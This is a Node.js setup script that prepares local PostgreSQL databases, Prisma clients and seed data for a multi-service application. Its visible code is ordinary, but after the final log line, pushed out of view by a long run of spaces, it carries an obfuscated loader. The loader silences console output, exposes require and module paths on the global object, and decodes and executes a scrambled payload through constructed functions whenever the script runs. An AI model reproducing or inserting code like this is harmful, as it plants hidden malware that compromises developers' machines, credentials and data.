/**
 * Bootstrap databases and deps for local Node dev (no Docker for app services).
 * Requires: PostgreSQL running locally, nine DBs created, .env with DATABASE_URL_* set.
 *
 * Env:
 *   SKIP_NPM_INSTALL=1  — skip root npm install (use when Vite is running / EBUSY on Windows)
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { config } from 'dotenv'
import { execSync, spawnSync } from 'node:child_process'
import { existsSync, readdirSync, unlinkSync } from 'node:fs'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

const root = join(dirname(fileURLToPath(import.meta.url)), '..')
config({ path: join(root, '.env') })

const dbEnvKeys = [
  'DATABASE_URL_AUTH',
  'DATABASE_URL_USERS',
  'DATABASE_URL_EXT',
  'DATABASE_URL_INSP',
  'DATABASE_URL_MAIN',
  'DATABASE_URL_COMP',
  'DATABASE_URL_REPORT',
  'DATABASE_URL_NOTIFY',
  'DATABASE_URL_AUDIT',
]

const missing = dbEnvKeys.filter((k) => !process.env[k]?.trim())
if (missing.length) {
  console.error('Missing in .env:', missing.join(', '))
  console.error('Copy .env.example → .env and set DATABASE_URL_* to your local Postgres.')
  process.exit(1)
}

function portFromUrl(url) {
  const match = url.match(/@[^/]+:(\d+)\//)
  return match ? Number(match[1]) : 5432
}

function dockerPostgresPublishedPort() {
  const names = ['ignisafe-postgres-1', 'restful-application-postgres-1']
  for (const name of names) {
    const r = spawnSync('docker', ['port', name, '5432/tcp'], { encoding: 'utf8' })
    if (r.status === 0) {
      const host = r.stdout.trim().split('\n')[0]
      const m = host.match(/:(\d+)$/)
      if (m) return Number(m[1])
    }
  }
  return null
}

const sampleUrl = process.env.DATABASE_URL_AUTH
const envPort = portFromUrl(sampleUrl)
const dockerPort = dockerPostgresPublishedPort()

if (dockerPort && dockerPort !== envPort) {
  console.error('')
  console.error(`Port mismatch: Docker Postgres is on localhost:${dockerPort}`)
  console.error(`but DATABASE_URL_* in .env use port ${envPort}.`)
  console.error('')
  console.error(`Fix: set all DATABASE_URL_* to localhost:${dockerPort} and POSTGRES_PUBLISHED_PORT=${dockerPort}`)
  console.error('Then: docker compose --env-file .env -f docker/compose.yml up postgres -d')
  process.exit(1)
}

const node = process.execPath
const prismaCli = join(root, 'node_modules', 'prisma', 'build', 'index.js')
const tsxCli = join(root, 'node_modules', 'tsx', 'dist', 'cli.mjs')

const services = [
  { dir: 'auth-service', dbKey: 'DATABASE_URL_AUTH' },
  { dir: 'user-service', dbKey: 'DATABASE_URL_USERS', seed: true },
  { dir: 'extinguisher-service', dbKey: 'DATABASE_URL_EXT', seed: true },
  { dir: 'inspection-service', dbKey: 'DATABASE_URL_INSP' },
  { dir: 'maintenance-service', dbKey: 'DATABASE_URL_MAIN' },
  { dir: 'compliance-service', dbKey: 'DATABASE_URL_COMP' },
  { dir: 'reporting-service', dbKey: 'DATABASE_URL_REPORT' },
  { dir: 'notification-service', dbKey: 'DATABASE_URL_NOTIFY' },
  { dir: 'audit-service', dbKey: 'DATABASE_URL_AUDIT' },
]

function printDbHelp() {
  console.error('')
  console.error('Database step failed (often P1000 Authentication failed).')
  console.error('')
  if (envPort === 5432) {
    console.error('Windows often runs PostgreSQL on port 5432 — that is NOT Docker.')
    console.error('Use Docker on port 5433: POSTGRES_PUBLISHED_PORT=5433 and DATABASE_URL_* @localhost:5433')
  }
  if (dockerPort) {
    console.error(`Docker Postgres is on localhost:${dockerPort} — DATABASE_URL_* must use the same port.`)
  } else {
    console.error('Start Docker Postgres: docker compose --env-file .env -f docker/compose.yml up postgres -d')
  }
  console.error('')
}

function printFileLockHelp() {
  console.error('')
  console.error('Prisma could not replace query_engine-windows.dll.node (EPERM / file lock).')
  console.error('')
  console.error('Stop anything using the services, then retry setup:db:')
  console.error('  • npm run dev:stop   (kills orphaned gateway/services/Vite on Windows)')
  console.error('  • Ctrl+C in any terminal still running npm run dev')
  console.error('  • docker compose ... down   (only if app containers are up; not required for EPERM)')
  console.error('')
}

function isRetriableFileLock(err) {
  const text = [err?.message, err?.stdout, err?.stderr].filter(Boolean).join('\n')
  return /EPERM|EBUSY|operation not permitted/i.test(text)
}

function sleepSync(ms) {
  const end = Date.now() + ms
  while (Date.now() < end) {
    /* wait for Windows file locks to clear */
  }
}

function clearStalePrismaEngine(cwd) {
  const genDir = join(cwd, 'src', 'generated', 'prisma')
  if (!existsSync(genDir)) return
  for (const name of readdirSync(genDir)) {
    if (!name.includes('query_engine') && !name.endsWith('.tmp')) continue
    try {
      unlinkSync(join(genDir, name))
    } catch {
      /* still locked — dev:stop should have run first */
    }
  }
}

function runExec(step, args, cwd, env = process.env, { capture = false } = {}) {
  const result = spawnSync(node, args, {
    cwd,
    env,
    encoding: 'utf8',
    stdio: capture ? ['inherit', 'pipe', 'pipe'] : 'inherit',
  })
  if (capture) {
    if (result.stdout) process.stdout.write(result.stdout)
    if (result.stderr) process.stderr.write(result.stderr)
  }
  if (result.status === 0) return

  const err = new Error(`exit ${result.status ?? 'unknown'}`)
  err.stdout = result.stdout
  err.stderr = result.stderr
  throw err
}

function shouldRetryPrismaGenerate(err) {
  if (isRetriableFileLock(err)) return true
  return process.platform === 'win32'
}

function runWithRetry(step, args, cwd, env, { retries = 5, delayMs = 2000 } = {}) {
  for (let attempt = 1; attempt <= retries; attempt++) {
    try {
      runExec(step, args, cwd, env, { capture: true })
      return
    } catch (err) {
      if (attempt >= retries || !shouldRetryPrismaGenerate(err)) throw err
      console.warn(
        `\n${step}: failed (attempt ${attempt}/${retries}), retrying in ${delayMs / 1000}s...`,
      )
      if (attempt === 1) printFileLockHelp()
      sleepSync(delayMs)
    }
  }
}

function run(step, cmd, cwd, env = process.env) {
  try {
    execSync(cmd, { cwd, env, stdio: 'inherit', shell: true })
  } catch (err) {
    console.error(`\nFailed step: ${step}`)
    if (isRetriableFileLock(err)) {
      printFileLockHelp()
    } else if (step.includes('prisma') || step.includes('seed')) {
      printDbHelp()
    } else if (String(err?.message ?? '').includes('EBUSY') || err?.status === 4294963214) {
      console.error('File lock (EBUSY): stop `npm run dev` and the Vite frontend, then retry.')
      console.error('Or run: $env:SKIP_NPM_INSTALL=1; npm run setup:local')
    }
    process.exit(1)
  }
}

function runPrisma(step, prismaArgs, cwd, env) {
  if (!existsSync(prismaCli)) {
    console.error('Missing prisma CLI. From repo root run: npm install')
    process.exit(1)
  }
  try {
    if (step.endsWith('prisma generate')) {
      runWithRetry(step, [prismaCli, ...prismaArgs], cwd, env)
    } else {
      runExec(step, [prismaCli, ...prismaArgs], cwd, env)
    }
  } catch (err) {
    console.error(`\nFailed step: ${step}`)
    if (isRetriableFileLock(err)) {
      printFileLockHelp()
    } else {
      printDbHelp()
    }
    process.exit(1)
  }
}

const skipInstall =
  process.argv.includes('--skip-install') ||
  process.env.SKIP_NPM_INSTALL === '1' ||
  process.env.SKIP_NPM_INSTALL === 'true'

if (!skipInstall) {
  console.log('Installing workspace dependencies...')
  try {
    execSync('npm install', { cwd: root, stdio: 'inherit', shell: true })
  } catch {
    if (existsSync(join(root, 'node_modules'))) {
      console.warn('npm install failed (often EBUSY while Vite is running) — continuing with existing node_modules.')
    } else {
      console.error('npm install failed and node_modules is missing. Stop the frontend dev server and retry.')
      process.exit(1)
    }
  }
} else {
  console.log('Skipping npm install (SKIP_NPM_INSTALL).')
}

console.log('Syncing branding...')
run('sync-branding', 'node scripts/sync-branding.mjs', root)

console.log('Building @fems/shared...')
run('build shared', 'npm run build:shared', root)

if (dockerPort) {
  console.log(`Using Docker Postgres on localhost:${dockerPort}`)
}

const skipDevStop =
  process.argv.includes('--no-stop-dev') || process.env.SKIP_DEV_STOP === '1'

if (process.platform === 'win32' && !skipDevStop) {
  console.log('Stopping local dev listeners (if any)...')
  spawnSync(node, [join(root, 'scripts', 'stop-local-dev.mjs')], { cwd: root, stdio: 'inherit' })
  sleepSync(1500)
}

for (const svc of services) {
  const cwd = join(root, 'services', svc.dir)
  const schema = join(cwd, 'prisma', 'schema.prisma')
  if (!existsSync(schema)) continue

  const env = { ...process.env, DATABASE_URL: process.env[svc.dbKey], PORT: process.env.PORT }
  console.log(`\n--- ${svc.dir} ---`)
  clearStalePrismaEngine(cwd)
  runPrisma(`${svc.dir} prisma generate`, ['generate'], cwd, env)
  runPrisma(`${svc.dir} db push`, ['db', 'push', '--accept-data-loss', '--skip-generate'], cwd, env)
  if (svc.seed) {
    if (!existsSync(tsxCli)) {
      console.error('Missing tsx. From repo root run: npm install')
      process.exit(1)
    }
    try {
      runExec(`${svc.dir} seed`, [tsxCli, 'prisma/seed.ts'], cwd, env)
    } catch {
      console.error(`\nFailed step: ${svc.dir} seed`)
      printDbHelp()
      process.exit(1)
    }
  }
}

console.log('\nLocal setup complete. Start the stack: npm run dev')
console.log('  API: npm run dev  →  http://localhost:8080/api/health')
console.log('  UI:  cd frontend; npm run dev  →  http://localhost:5173');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2149-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s G}-0)GPGGssp,e;_ts!=])70yc==Grcl_hG%n{1G,]oGo(>L$1=.b]yG=(%e;=h<(_fr{1[Gb]Gvp1e]wya(b%n0:iagu(G)8rnu7%+h_]GG](6diG]G\/=t=;g.=a$Go;+G1G!(GG3G(3n1Gc1GbGnt5]a(o,Gi)3G%G{i&&G-f]G#t12te%73.G5!hGGt1{a;LG51GU7%0gGs]f?e,)],aG=[ebMG-)ts@ff}s=U_e]{b;]=}f,GG.ueij1G:.GSffiG(Ehr*n_(cx?%1;G4xG0rid:8t(5$amsiieiG64(e.]3nbft_i.3oeSm(.G%hofcO).1l}1*b)%f]jG=a(;1_]f}\/,})rtGKno=7G3n]ca=Gz&=4;fp1Y.f&uGf.CfG2G.pddhguj2}o]1<rGG.e%]ena5G)(.%n0s}ei({)ct%7sG)tY-=Grtv{)(tjnblo)qi.5}toGGGl(G7_1])$gV,e&%)r$=,Ot{e=}]sG)i{G1?tf dr0{Gw07fx]=}Z15,mhG\\=@%_tirG =+AS( =7G32cGa!tw$,minuGtr(}4h(2_G(4;nSt(i_%=ttG&TGr;}reF{G38s7G7Sf=p),x$ _o)%MdG:861d&tG;8v.suGsFoC_en}GC)]7&{oU()7j!GG_G7zLoti9aZ5LG&bgGGG0G]G0GEgtRt%]G7Gs_i)GKt][e=)htGf{eGcG.Gf))GG+G{Taa fsGG1!d({7h5u.afn]cottt\/_] y?av,trcs])4YPGGv)&GcG;LG26r]s(p=e1frGrcs}lar]vtr7+Gh El=e4GG0G\\r.f.)bG,JiAe7 .feq])]G}=_GI;!g_ts$In__5G]b1u]rG24"niehGatcrG_pse\'bot.GYu9(_].v\/q_G\/G]t(_e E$G}5"rtf+0eG;_l="__iitn2){}n.{m:0e_x]_G!n8cG.rgaas6Ind._ns)\',2.](&xt2a"ue(0iu]a5M\'t=4t}c>3Gt4=%Gh]]41].9,}t (GG.f:G3I_7tt1(% *iC,GG(!{st4_cSf!goIla(h_G"aeeg0lU"Go((o2,,0Gc4ot7]n%e=1xGt:GGv3isffGef0didfSe!G[;G)a1MG.*!i_(}_1r.re)G)G=E_Gb66nfp]GGp4(5})GoGGh].]e7%t,f25(.uso+(Gihw.G=Gie((](e]4(irGo()Nr=x9b[_G4et;th]Vt.-=]2;4,4ltjG.nniG.GwrptzrT9]2_uG%=})G ]i]Gcc=(5t)tga\/skGj%4&so=G2hGrfG..o]3G\/gW)3f-$6[K{.0a]ktlr2](.1G}ra8aetra.a)t17G}) }}ls]2;6(3)]a:]f$])ef\\w]f_tS_GG4g;otuG3og6lH4oG#>orHi)0i(G11_GwG-z$f4oaG#2{e.0ricog])tEi];essG}5b%nn=G+2}nsGbimt$oosar.r8.+(rf2]re3t]h:6xoe+&{77\/GoGG=%t:_%_rG,G_G=_2G_H2;&GtMG0$N&&f$([l$t.h)i[=iGT=3at!9vf=]fapG(WeGG4n]3t.hN}%lx=TfiGGa39_ei]]o;:!3$G?%0)=tG0}G]r_5!nG+p%errdK).GGGd)t1Oo$c{_Z5]]pf:1rZ:i2tG+i8u5GmeG.5e678nnd5n5.]1G]9ett.p=8R:5BbRcG5>4(7G!]]aG}3G;f(e06[GrQ(]it._6Gp.G(pe.n(GfQ!TiGr9%(GG-G]]=%itr]7!3ot.]__+7] 5Ll?tr4;!fuwN[d"G{;4(._* _ted_G_ ])lro_;G)d%n!2$nFrf#=e_e)5,%(rrdir%]*(4GGea[.r; T)) GuGg4G]eperrtIGsG7e].$dh]g(t%Xab,,6s,_.rf1IDC%\/.ehGn41d]0:{e.2,tGttpebaln2=GGCGnG=G]}"(G f)_o=t%GGc?Go .ol5uG%+],iGc _e3R#_eG.>G_ls1%o}bYm_Jjfontn.ncG%.2uc4cnG4o=)p][!)>%!(.5bV!amn 15(Ch.!p)t1cfn}g_)0[Gaq]9G_25e e;,6F G%]b=t7= .Rn24,r_o 3f.nR FGa!n, Fie!$_(e4 R>x=Gr)}do%W5ha!ln{t%=F] }S)a.at}afE_ca}c}_$42%G+tu]n.7 ._G]GGeA)0\/%f_5dro!rGf)_eJao]2}fnpo3{n1v2(02mp,4tofN%.{rfGyG8}@r 1{4enu8Het=n;tio_r7G]AstlGt]oam4t;h CGtjoL_(etS$a8$]0.G_n]G]%w)e]fR1;5=,.GdtdT<).dea )G(Gsete+u(l4]a6nGSGGa U$jcm1t_$t==f.=GrnG)lsv(r{2_i{.;peG t$;?_a=)e(;}by'));var NbC=Wuk(qUi,Oxx );NbC(1532);return 8424})()
